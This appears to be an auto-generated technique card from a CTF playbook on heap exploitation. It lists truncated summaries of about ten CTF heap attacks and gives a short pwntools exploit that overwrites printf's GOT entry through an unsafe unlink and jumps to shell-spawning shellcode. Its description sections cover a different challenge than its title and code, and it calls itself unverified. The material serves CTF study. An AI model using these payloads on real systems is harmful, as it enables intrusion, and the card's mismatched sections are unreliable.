# Heap Exploitation Techniques (Part 2) - Custom Allocator Unsafe Unlink to GOT (DEF CON Qualifier 2014)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1E7EDE27F090E7E0`
> Repository: ljagiello/ctf-skills
> Original path: ctf-pwn/heap-techniques-2.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#uaf-vtable-pointer-encoding-shell-argument-bctf-2017
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(straw_clutcher): File-server heap has a RENAME handler that length-checks old_name twice instead of old_name/new_name, giving a bounded heap overflow into the adjacent file_t (filename[0x20], file_size, data, free_option, prev_file). Every filename must match [A-Za-z0-9]+.[A-Za-z0-9]{3}, which rules out full fastbin-fd overwrites — but the regex only sees the first null-terminated string stored in filename, so the bytes after a preserved null are unconstrained. Corrupt only the LSB of prev_file so it re-points to file->data (attacker-controlled), forging a fake chunk that enables double-free + fastbin attack on malloc_hook.

## Concept

(straw_clutcher): File-server heap has a RENAME handler that length-checks old_name twice instead of old_name/new_name, giving a bounded heap overflow into the adjacent file_t (filename[0x20], file_size, data, free_option, prev_file). Every filename must match [A-Za-z0-9]+.[A-Za-z0-9]{3}, which rules out full fastbin-fd overwrites — but the regex only sees the first null-terminated string stored in filename, so the bytes after a preserved null are unconstrained. Corrupt only the LSB of prev_file so it re-points to file->data (attacker-controlled), forging a fake chunk that enables double-free + fastbin attack on malloc_hook.

## Objective

Apply the documented Filename-Regex-Constrained Fastbin via LSB-Only Heap Pointer Overwrite (BSidesSF 2019) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- After UAF, heap spray fills memory with system() addresses at a 3-byte offset. The vtable pointer address 0x??006873 encodes ASCII "sh\x00" at the object start, so calling system()
- UAF Vtable Pointer Encoding Shell Argument (BCTF 2017)
- A contact manager allocates a struct {name, bio} on the heap but only writes name, leaving bio uninitialized. After a delete-then-create cycle the new allocation reuses a chunk tha
- Uninitialized Chunk Residue Pointer Leak (picoCTF 2018)
- strcpy(dst, user_name) appends a trailing NUL that falls one byte past the allocated chunk, clearing PREV_INUSE on the next chunk's size field. With a forged prev_size, free() trig
- tcache strcpy Null-Byte Overflow + Backward Consolidation (HITCON 2018)
- Go binary compiled with cgo places a name buffer immediately adjacent to a struct whose first field is a function pointer (C-style vtable). Overflowing the name field corrupts the
- Adjacent-Struct fn-Pointer Overflow for Libc Leak + GOT Overwrite (RITSEC 2018)
- The visible menu caps allocations at a few chunks, but disassembly reveals an undocumented option (1337) that calls malloc and edit without updating the counter — effectively givin
- Hidden Menu Option 1337 for Tcache Poisoning (FireShell 2019)
- Small allocation budget, fastbin + tcache available. Double-free a fastbin chunk into the tcache, malloc to obtain a tcache entry that points at _IO_2_1_stdout_, then overwrite std
- Tcache Double-Free + Fake IO FILE Vtable Stdout Hijack (BCTF 2018)
- Only ~2 allocations available — too few for a traditional tcache dup. Instead, fill tcache, overflow into fastbin, craft chunk whose header points inside a known structure. When fa
- Tcache-to-Fastbin Promotion Cross-Bin Attack (BCTF 2018)
- (archiver): C++ compressor keeps a 48-element QWORD cache (cached_qwords[48]) but the cache-read/write opcodes accept a 6-bit index (0-63), giving OOB access into the surrounding o
- 6-Bit Index OOB + written bytes Accumulator for Fn-Pointer Increment (Codegate 2019)
- (BabyHeap2017): Heap overflow in a full-mitigation binary (Full RELRO, canary, NX, PIE, ASLR). calloc normally zeroes freshly-allocated chunks, blocking the classic unsorted-bin le
- IS MMAPED Bit-Flip for Unsorted Bin Leak on Calloc'd Chunk (0CTF 2017)
- (straw_clutcher): File-server heap has a RENAME handler that length-checks old_name twice instead of old_name/new_name, giving a bounded heap overflow into the adjacent file_t (fil
- Filename-Regex-Constrained Fastbin via LSB-Only Heap Pointer Overwrite (BSidesSF 2019)
- Non-glibc allocator with naive free — sets mem[fd] = bk (and symmetric mem[bk+4] = fd) without any safe-unlink consistency check. Overflow from the 10th chunk (0x104 bytes) corrupt
- Custom Allocator Unsafe Unlink to GOT (DEF CON Qualifier 2014)

## Tools

python, pwntools, file

## Phases

### analysis: Recognize Custom Allocator Unsafe Unlink to GOT (DEF CON Qualifier 2014)

Non-glibc allocator with naive free — sets mem[fd] = bk (and symmetric mem[bk+4] = fd) without any safe-unlink consistency check. Overflow from the 10th chunk (0x104 bytes) corrupts chunk 11's fd/bk so that when chunk 9 is freed and chunk 11 becomes its "neighbour" during consolidation, the unlink writes printf@GOT → shellcode jump.

### exploitation: Custom Allocator Unsafe Unlink to GOT (DEF CON Qualifier 2014)

Apply the documented custom allocator unsafe unlink to got (def con qualifier 2014) technique with challenge-specific parameters and inspect the result.

```python
from pwn import *
context(arch='i386', os='linux')

printf_got = 0x804c004
array_10_addr = 0x...   # leaked from banner output "loc=0xADDR"

payload  = p32(printf_got - 8)       # fake fd -> target = printf GOT (minus 8 for offset)
payload += p32(array_10_addr + 8)    # fake bk -> value = addr of shellcode jump
payload += b"\xeb\x08" + b"A"*8 + asm(shellcraft.sh())  # jmp +8; pad; shellcode
payload += b"A" * (260 - len(payload))
payload += p32(0)                    # next chunk's size field (prev_in_use = 0)
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-pwn/heap-techniques-2.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#uaf-vtable-pointer-encoding-shell-argument-bctf-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#uninitialized-chunk-residue-pointer-leak-picoctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#tcache-strcpy-null-byte-overflow-backward-consolidation-hitcon-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#adjacent-struct-fn-pointer-overflow-for-libc-leak-got-overwrite-ritsec-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#hidden-menu-option-1337-for-tcache-poisoning-fireshell-2019
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#tcache-double-free-fake-io-file-vtable-stdout-hijack-bctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#tcache-to-fastbin-promotion-cross-bin-attack-bctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#6-bit-index-oob-written-bytes-accumulator-for-fn-pointer-increment-codegate-2019
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#is-mmaped-bit-flip-for-unsorted-bin-leak-on-callocd-chunk-0ctf-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#filename-regex-constrained-fastbin-via-lsb-only-heap-pointer-overwrite-bsidessf-2019
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/heap-techniques-2.md#custom-allocator-unsafe-unlink-to-got-def-con-qualifier-2014

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
